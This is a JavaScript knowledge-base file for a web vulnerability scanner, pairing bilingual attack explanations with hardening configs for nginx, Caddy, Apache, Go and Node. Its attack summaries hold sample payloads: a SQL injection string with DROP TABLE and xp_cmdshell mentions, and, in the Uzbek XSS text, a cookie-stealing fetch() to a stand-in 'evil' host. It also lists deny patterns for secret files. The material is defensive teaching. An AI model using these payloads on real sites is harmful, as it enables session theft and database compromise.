/* content.js - the knowledge base entries.
 *
 * One entry per vulnerability family Sift reports. `slug` is the deep-link
 * anchor: findings link to https://<kb>/#<slug>, so a slug must never be
 * renamed without updating internal/finding/kb.go.
 *
 * Text is bilingual; code is not translated.
 */

window.KB_ENTRIES = [
  {
    slug: 'missing-csp',
    severity: 'medium',
    title: { uz: 'Content-Security-Policy (CSP) yo‘q', en: 'Missing Content-Security-Policy' },
    attack: {
      uz: 'CSP bo‘lmasa, sahifaga qandaydir yo‘l bilan script tushsa, brauzer uni ishonchli kodday bajaradi. Xaker izoh maydoni, URL parametri yoki buzilgan CDN orqali <script> kiritadi → foydalanuvchining sessiya cookie’si o‘g‘irlanadi, forma ma’lumotlari yashirin saytga yuboriladi. CSP aynan shu “kutilmagan script”ni bloklaydi.',
      en: 'Without CSP, any script that reaches the page - through a comment field, a URL parameter or a compromised CDN - runs with full trust. The attacker steals the session cookie or exfiltrates form data. CSP blocks exactly that unexpected script.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; img-src \'self\' data:; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'" always;' },
      { tool: 'caddy', code: 'header Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; img-src \'self\' data:; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'"' },
      { tool: 'apache', code: 'Header always set Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'"' },
      { tool: 'go', code: 'w.Header().Set("Content-Security-Policy", "default-src \'self\'; script-src \'self\'; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'")' },
      { tool: 'node', code: "app.use(helmet.contentSecurityPolicy({ directives: { defaultSrc: [\"'self'\"], scriptSrc: [\"'self'\"], objectSrc: [\"'none'\"], baseUri: [\"'none'\"], frameAncestors: [\"'none'\"] } }));" }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'missing-hsts',
    severity: 'medium',
    title: { uz: 'Strict-Transport-Security (HSTS) yo‘q', en: 'Missing Strict-Transport-Security' },
    attack: {
      uz: 'Birinchi tashrif http orqali bo‘lsa, xaker Wi-Fi yoki DNS darajasida javobni o‘zgartirib, foydalanuvchini soxta http sahifasiga tushirishi mumkin (SSL-strip). HSTS brauzerga “bu domenga faqat https bilan kir” deb aytadi va bu hujumni to‘xtatadi.',
      en: 'On the first http visit an attacker on the network can rewrite the response and downgrade the user to a fake http page (SSL stripping). HSTS tells the browser to use https only for this domain, which closes that window.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;' },
      { tool: 'caddy', code: 'header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"' },
      { tool: 'apache', code: 'Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"' },
      { tool: 'go', code: 'w.Header().Set("Strict-Transport-Security", "max-age=63072000; includeSubDomains; preload")' },
      { tool: 'node', code: 'app.use(helmet.hsts({ maxAge: 63072000, includeSubDomains: true, preload: true }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'clickjacking',
    severity: 'medium',
    title: { uz: 'Clickjacking (X-Frame-Options / frame-ancestors yo‘q)', en: 'Clickjacking (missing X-Frame-Options)' },
    attack: {
      uz: 'Xaker sizning saytingizni ko‘rinmas iframe ichida ochib, ustiga “Sovg‘a olish” tugmasini chizadi. Foydalanuvchi ko‘rgan tugmani bosadi, aslida esa ostidagi “Parolni o‘zgartirish” yoki “To‘lovni tasdiqlash” tugmasi bosiladi.',
      en: 'The attacker frames your site invisibly and draws a decoy button on top. The user clicks the decoy, but the click lands on the real "change password" or "confirm payment" control underneath.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header X-Frame-Options "DENY" always;\nadd_header Content-Security-Policy "frame-ancestors \'none\'" always;' },
      { tool: 'caddy', code: 'header X-Frame-Options "DENY"\nheader Content-Security-Policy "frame-ancestors \'none\'"' },
      { tool: 'apache', code: 'Header always set X-Frame-Options "DENY"\nHeader always set Content-Security-Policy "frame-ancestors \'none\'"' },
      { tool: 'go', code: 'w.Header().Set("X-Frame-Options", "DENY")\nw.Header().Set("Content-Security-Policy", "frame-ancestors \'none\'")' },
      { tool: 'node', code: 'app.use(helmet.frameguard({ action: \'deny\' }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'weak-tls',
    severity: 'high',
    title: { uz: 'Zaif TLS versiyasi yoki shifrlar', en: 'Weak TLS versions or ciphers' },
    attack: {
      uz: 'TLS 1.0/1.1, RC4, 3DES yoki eksport shifrlari ma’lum hujumlarga ochiq (BEAST, POODLE, Sweet32). Tarmoqdagi xaker shifrlangan trafikni ushlab, uni ochishga urinadi yoki downgrade qilib ochiq matnga tushiradi. Sertifikat muddati o‘tgan bo‘lsa, brauzer ogohlantiradi, lekin ilova davom etishi mumkin.',
      en: 'TLS 1.0/1.1, RC4, 3DES and export ciphers are exposed to known attacks (BEAST, POODLE, Sweet32). An on-path attacker records the traffic and tries to decrypt or downgrade it. An expired certificate only warns the browser; apps may keep going.'
    },
    fix: [
      { tool: 'nginx', code: 'ssl_protocols TLSv1.2 TLSv1.3;\nssl_prefer_server_ciphers off;\nssl_ciphers "ECDHE+AESGCM:ECDHE+CHACHA20";\nssl_session_timeout 1d;' },
      { tool: 'caddy', code: 'tls {\n  protocols tls1.2 tls1.3\n}' },
      { tool: 'apache', code: 'SSLProtocol -all +TLSv1.2 +TLSv1.3\nSSLCipherSuite ECDHE+AESGCM:ECDHE+CHACHA20\nSSLHonorCipherOrder off' },
      { tool: 'go', code: 'srv := &http.Server{Addr: ":443", TLSConfig: &tls.Config{MinVersion: tls.VersionTLS12}}' },
      { tool: 'node', code: 'const https = require(\'https\');\nhttps.createServer({ minVersion: \'TLSv1.2\', key, cert }, app);' }
    ],
    verify: 'sift sslscan https://example.com'
  },
  {
    slug: 'cors',
    severity: 'high',
    title: { uz: 'CORS noto‘g‘ri sozlangan', en: 'CORS misconfiguration' },
    attack: {
      uz: 'Server `Access-Control-Allow-Origin: *` yoki `Origin`ni so‘zsiz qaytarsa, xakerning saytidagi script sizning domeningiz API’siga brauzer orqali murojaat qilib, cookie bilan autentifikatsiya qilingan javoblarni o‘qib oladi. `Allow-Credentials: true` bilan bu ayniqsa xavfli.',
      en: 'If the server reflects any Origin (or allows *) together with credentials, a script on the attacker\'s site can call your API through the victim\'s browser and read authenticated responses.'
    },
    fix: [
      { tool: 'nginx', code: 'set $cors "";\nif ($http_origin ~* "^https://(app|www)\\.example\\.com$") { set $cors $http_origin; }\nadd_header Access-Control-Allow-Origin $cors always;\nadd_header Vary Origin always;' },
      { tool: 'caddy', code: '@cors header Origin https://app.example.com\nheader @cors Access-Control-Allow-Origin "https://app.example.com"\nheader Vary Origin' },
      { tool: 'apache', code: 'SetEnvIf Origin "^https://app\\.example\\.com$" CORS=$0\nHeader always set Access-Control-Allow-Origin "%{CORS}e" env=CORS\nHeader always set Vary Origin' },
      { tool: 'go', code: 'allowed := map[string]bool{"https://app.example.com": true}\nif o := r.Header.Get("Origin"); allowed[o] {\n  w.Header().Set("Access-Control-Allow-Origin", o)\n  w.Header().Set("Vary", "Origin")\n}' },
      { tool: 'node', code: 'app.use(cors({ origin: [\'https://app.example.com\'], credentials: true }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'exposed-env-git',
    severity: 'critical',
    title: { uz: 'Ochiq .env yoki .git fayllari', en: 'Exposed .env or .git' },
    attack: {
      uz: 'Xaker `/.env`, `/.git/config` kabi standart yo‘llarni skanerlaydi. `.env`dan API kalitlar, DB parollari, JWT secret chiqadi; `.git`dan butun manba kod va eski commitlardagi sirlar tiklanadi. Bu to‘g‘ridan-to‘g‘ri tizimni egallashga olib keladi.',
      en: 'The attacker probes well-known paths. .env leaks API keys, database passwords and JWT secrets; .git exposes the whole source history including old secrets. Either can lead to full takeover.'
    },
    fix: [
      { tool: 'nginx', code: 'location ~ /\\.(env|git|htaccess|svn) { deny all; return 404; }\nlocation ~* \\.(pem|key|p12)$ { deny all; return 404; }' },
      { tool: 'caddy', code: '@sensitive path /.env /.git/*\nrespond @sensitive 404' },
      { tool: 'apache', code: '<FilesMatch "^\\.(env|git|htaccess|svn)">\n  Require all denied\n</FilesMatch>' },
      { tool: 'go', code: '// Never serve the project root: embed only the built assets.\n//go:embed public/*\nvar public embed.FS\nhttp.Handle("/", http.FileServer(http.FS(sub)))' },
      { tool: 'node', code: "app.use((req, res, next) => {\n  if (/\\/(\\.env|\\.git|\\..+)$/.test(req.path)) return res.status(404).end();\n  next();\n});" }
    ],
    verify: 'sift dirbust https://example.com'
  },
  {
    slug: 'sql-injection',
    severity: 'critical',
    title: { uz: 'SQL in’ektsiyasi (SQLi)', en: 'SQL injection' },
    attack: {
      uz: 'Xaker `?id=1\' OR \'1\'=\'1` kabi qiymat yuboradi. Kod bu qiymatni so‘rovga ulasa, xaker butun bazani o‘qiy oladi (`UNION SELECT`), parol hash’larini chiqaradi yoki `DROP TABLE` bilan ma’lumotni o‘chiradi. Ba’zi holatlarda `xp_cmdshell` orqali buyruq ham bajariladi.',
      en: 'The attacker sends a value like ?id=1\' OR \'1\'=\'1. If the code concatenates it into a query, they can read the whole database (UNION SELECT), dump password hashes or destroy data. Some stacks even allow command execution.'
    },
    fix: [
      { tool: 'go', code: '// Parameterised query: the driver sends the value separately.\nrow := db.QueryRow("SELECT email FROM users WHERE id = ?", id)' },
      { tool: 'node', code: '// Parameterised query, never string concatenation.\nconst row = await pool.query(\'SELECT email FROM users WHERE id = $1\', [id]);' },
      { tool: 'nginx', code: '# Defence in depth only - it cannot fix an injection in the app.\nlocation / { limit_req zone=api burst=20 nodelay; }' },
      { tool: 'caddy', code: '# Defence in depth only - the real fix is a parameterised query.\nheader X-Content-Type-Options "nosniff"' },
      { tool: 'apache', code: '# Defence in depth only - the real fix is a parameterised query.\nHeader always set X-Content-Type-Options "nosniff"' }
    ],
    verify: 'sift fuzz https://example.com/item?id=1'
  },
  {
    slug: 'xss',
    severity: 'high',
    title: { uz: 'Cross-site scripting (XSS)', en: 'Cross-site scripting (XSS)' },
    attack: {
      uz: 'Xaker `<img src=x onerror=fetch(\'//evil/\'+document.cookie)>` yuboradi. Sayt uni ekranga chiqarsa, brauzer scriptni bajaradi: session cookie o‘g‘irlanadi, klaviatura bosishlari kuzatiladi, foydalanuvchi nomidan so‘rovlar yuboriladi. Saqlangan XSS bo‘lsa, har bir tashrif buyuruvchiga ta’sir qiladi.',
      en: 'The attacker submits a payload such as <img src=x onerror=...>. If the page renders it as HTML, the browser runs it: cookies are stolen, keystrokes logged, requests sent as the victim. Stored XSS hits every visitor.'
    },
    fix: [
      { tool: 'go', code: '// Escape at output; html/template does it automatically.\ntmpl := template.Must(template.New("p").Parse(`<p>{{.Comment}}</p>`))\ntmpl.Execute(w, data)' },
      { tool: 'node', code: '// Escape on output; never build HTML by concatenation.\nres.send(`<p>${escapeHtml(comment)}</p>`);' },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "script-src \'self\'; object-src \'none\'" always;\nadd_header X-Content-Type-Options "nosniff" always;' },
      { tool: 'caddy', code: 'header Content-Security-Policy "script-src \'self\'; object-src \'none\'"\nheader X-Content-Type-Options "nosniff"' },
      { tool: 'apache', code: 'Header always set Content-Security-Policy "script-src \'self\'; object-src \'none\'"\nHeader always set X-Content-Type-Options "nosniff"' }
    ],
    verify: 'sift fuzz https://example.com/search?q=test'
  },
  {
    slug: 'jwt',
    severity: 'high',
    title: { uz: 'JWT zaifliklari', en: 'JWT weaknesses' },
    attack: {
      uz: 'Xaker `alg:none` qilib imzoni olib tashlaydi, `HS256`ga o‘tib ochiq kalitni HMAC secret sifatida ishlatadi, yoki zaif secretni brute-force qiladi. Natijada token ichidagi `role:admin`ni o‘zgartirib, boshqa foydalanuvchi (yoki admin) sifatida kiradi. Muddati cheklanmagan token abadiy ishlaydi.',
      en: 'The attacker strips the signature (alg:none), switches HS256 to HMAC over the public key, or brute-forces a weak secret, then edits role:admin inside the token and acts as another user. Tokens without expiry live forever.'
    },
    fix: [
      { tool: 'go', code: 'tok, err := jwt.Parse(tokenStr, func(t *jwt.Token) (any, error) {\n  if _, ok := t.Method.(*jwt.SigningMethodHMAC); !ok { return nil, fmt.Errorf("unexpected alg") }\n  return secret, nil\n}, jwt.WithValidMethods([]string{"HS256"}), jwt.WithExpirationRequired())' },
      { tool: 'node', code: "jwt.verify(token, secret, { algorithms: ['HS256'], complete: false });" },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "script-src \'self\'" always;\n# Cookies that carry tokens must be HttpOnly and Secure.\nproxy_cookie_path / "/; HttpOnly; Secure; SameSite=Lax";' },
      { tool: 'caddy', code: 'header Set-Cookie "session=...; HttpOnly; Secure; SameSite=Lax"' },
      { tool: 'apache', code: 'Header always edit Set-Cookie (.*) "$1; HttpOnly; Secure; SameSite=Lax"' }
    ],
    verify: 'sift jwt eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.signature'
  },
  {
    slug: 'open-ports',
    severity: 'high',
    title: { uz: 'Ochiq portlar va ortiqcha xizmatlar', en: 'Open ports and unnecessary services' },
    attack: {
      uz: 'Xaker port skanerlaydi va ochiq 22, 3306, 6379, 9200, 2375 kabi xizmatlarni topadi. Parolsiz Redis yoki Elasticsearch orqali ma’lumot o‘qiladi, Docker API orqali konteyner egallanadi, eski SSH versiyasi esa zaiflikdan foydalaniladi. Har bir ochiq port hujum maydonini kengaytiradi.',
      en: 'A port scan reveals 22, 3306, 6379, 9200, 2375 and friends. An unauthenticated Redis or Elasticsearch leaks data, the Docker API gives a container shell, an old SSH version is exploited. Every open port widens the attack surface.'
    },
    fix: [
      { tool: 'nginx', code: '# Terminate TLS and proxy only what is needed.\nserver {\n  listen 443 ssl;\n  location /api/ { proxy_pass http://127.0.0.1:8081; }\n}' },
      { tool: 'caddy', code: 'example.com {\n  reverse_proxy 127.0.0.1:8081\n}' },
      { tool: 'apache', code: '<VirtualHost *:443>\n  SSLEngine on\n  ProxyPass "/api/" "http://127.0.0.1:8081/"\n</VirtualHost>' },
      { tool: 'go', code: '// Bind services to loopback when they sit behind a proxy.\nhttp.ListenAndServe("127.0.0.1:8081", mux)' },
      { tool: 'node', code: '// Bind to loopback behind the reverse proxy.\napp.listen(8081, \'127.0.0.1\');' }
    ],
    verify: 'sift portscan example.com'
  },
  {
    slug: 'rate-limit',
    severity: 'medium',
    title: { uz: 'Rate limit yo‘q (DDoS / resurslarni tugatish)', en: 'No rate limiting (DDoS / resource exhaustion)' },
    attack: {
      uz: 'Xaker bitta endpointga sekundiga minglab so‘rov yuboradi (yoki parolni brute-force qiladi). CPU, DB ulanishlari, xotira tugaydi va haqiqiy foydalanuvchilar uchun sayt yotadi. Login endpointida rate limit bo‘lmasa, parollar ham cheksiz sinab ko‘riladi.',
      en: 'The attacker floods one endpoint (or brute-forces a login). CPU, database connections and memory run out and the site goes down for real users. Without a login limit, passwords are also guessed without bound.'
    },
    fix: [
      { tool: 'nginx', code: 'limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;\nserver {\n  location /api/ { limit_req zone=api burst=20 nodelay; }\n  location /login { limit_req zone=api burst=5 nodelay; }\n}' },
      { tool: 'caddy', code: 'rate_limit {\n  zone api {\n    key {remote_host}\n    events 100\n    window 1m\n  }\n}' },
      { tool: 'apache', code: 'LoadModule ratelimit_module modules/mod_ratelimit.so\n<Location "/login">\n  SetOutputFilter RATE_LIMIT\n  SetEnv rate-limit 5\n</Location>' },
      { tool: 'go', code: 'lim := rate.NewLimiter(rate.Limit(10), 20)\nhttp.HandleFunc("/api/", func(w http.ResponseWriter, r *http.Request) {\n  if !lim.Allow() { http.Error(w, "too many requests", 429); return }\n})' },
      { tool: 'node', code: "app.use('/api', rateLimit({ windowMs: 60000, max: 100 }));" }
    ],
    verify: 'sift run --url https://example.com --users 200 --duration 30'
  }
];
